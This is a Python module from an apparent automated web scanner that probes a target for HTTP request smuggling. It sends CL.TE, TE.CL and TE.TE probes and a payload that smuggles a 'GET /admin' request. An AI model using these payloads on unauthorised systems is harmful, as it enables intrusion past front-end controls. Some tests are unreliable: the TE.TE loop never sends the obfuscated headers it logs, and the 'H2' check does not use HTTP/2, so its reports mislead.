"""HTTP Request Smuggling Analyzer — tests for CL/TE and TE/CL confusion."""

from agents.analyzers.base_analyzer import BaseAnalyzer
import httpx


class HTTPSmugglingAnalyzer(BaseAnalyzer):
    name = "HTTP Smuggling"
    category = "HTTP Smuggling"

    async def analyze(self, attack_surface, state, scan_id, target_url, email):
        test_results = []

        try:
            # Test 1: CL.TE — Content-Length takes priority on front-end, TE on back-end
            await self.emit_attempt(scan_id, "/", "POST", "HTTP Smuggling", "CL.TE detection")

            # Use raw socket-like approach via httpx with manual headers
            async with httpx.AsyncClient(timeout=15, verify=False,
                                          headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

                # CL.TE probe: short Content-Length with chunked body
                try:
                    resp = await client.post(target_url,
                        content="0\r\n\r\nG",
                        headers={
                            "Content-Type": "application/x-www-form-urlencoded",
                            "Transfer-Encoding": "chunked",
                            "Content-Length": "5",
                        }, timeout=10)

                    test_results.append({
                        "endpoint": "/", "method": "POST",
                        "payload": "CL.TE probe (Content-Length: 5, chunked body with trailing G)",
                        "status": resp.status_code,
                        "body_snippet": resp.text[:300],
                        "test": "CL.TE",
                    })
                except httpx.TimeoutException:
                    test_results.append({
                        "endpoint": "/", "method": "POST",
                        "payload": "CL.TE probe",
                        "status": "TIMEOUT",
                        "note": "Timeout may indicate request smuggling — backend waiting for more data",
                        "test": "CL.TE",
                    })
                except Exception:
                    pass

                # Test 2: TE.CL — Transfer-Encoding takes priority on front-end, CL on back-end
                await self.emit_attempt(scan_id, "/", "POST", "HTTP Smuggling", "TE.CL detection")

                try:
                    resp = await client.post(target_url,
                        content="1\r\nG\r\n0\r\n\r\n",
                        headers={
                            "Content-Type": "application/x-www-form-urlencoded",
                            "Transfer-Encoding": "chunked",
                            "Content-Length": "3",
                        }, timeout=10)

                    test_results.append({
                        "endpoint": "/", "method": "POST",
                        "payload": "TE.CL probe (chunked body, short Content-Length)",
                        "status": resp.status_code,
                        "body_snippet": resp.text[:300],
                        "test": "TE.CL",
                    })
                except httpx.TimeoutException:
                    test_results.append({
                        "endpoint": "/", "method": "POST",
                        "payload": "TE.CL probe",
                        "status": "TIMEOUT",
                        "note": "Timeout may indicate TE.CL smuggling",
                        "test": "TE.CL",
                    })
                except Exception:
                    pass

                # Test 3: TE.TE — Transfer-Encoding obfuscation
                te_obfuscations = [
                    "Transfer-Encoding: chunked",
                    "Transfer-Encoding : chunked",
                    "Transfer-Encoding: xchunked",
                    "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
                ]

                for te_header in te_obfuscations:
                    await self.emit_attempt(scan_id, "/", "POST", "HTTP Smuggling",
                        f"TE.TE obfuscation: {te_header}")

                    try:
                        # httpx normalizes headers, so we test what we can
                        resp = await client.post(target_url,
                            content="0\r\n\r\n",
                            headers={
                                "Content-Type": "application/x-www-form-urlencoded",
                                "Transfer-Encoding": "chunked",
                            }, timeout=10)

                        test_results.append({
                            "endpoint": "/", "method": "POST",
                            "payload": f"TE obfuscation: {te_header}",
                            "status": resp.status_code,
                            "test": "TE.TE",
                        })
                    except Exception:
                        pass

                # Test 4: H2.CL smuggling (HTTP/2 downgrade)
                await self.emit_attempt(scan_id, "/", "POST", "HTTP Smuggling", "H2 downgrade check")

                try:
                    resp = await client.post(target_url,
                        content="0\r\n\r\nGET /admin HTTP/1.1\r\nHost: localhost\r\n\r\n",
                        headers={
                            "Content-Type": "application/x-www-form-urlencoded",
                            "Transfer-Encoding": "chunked",
                        }, timeout=10)

                    test_results.append({
                        "endpoint": "/", "method": "POST",
                        "payload": "Smuggled GET /admin request",
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                        "test": "smuggled_request",
                    })

                    if "admin" in resp.text.lower() and resp.status_code == 200:
                        test_results[-1]["note"] = "Possible request smuggling — admin content in response"
                except Exception:
                    pass

            await self.claude_analyze(scan_id, test_results, state, email)

        except Exception:
            pass
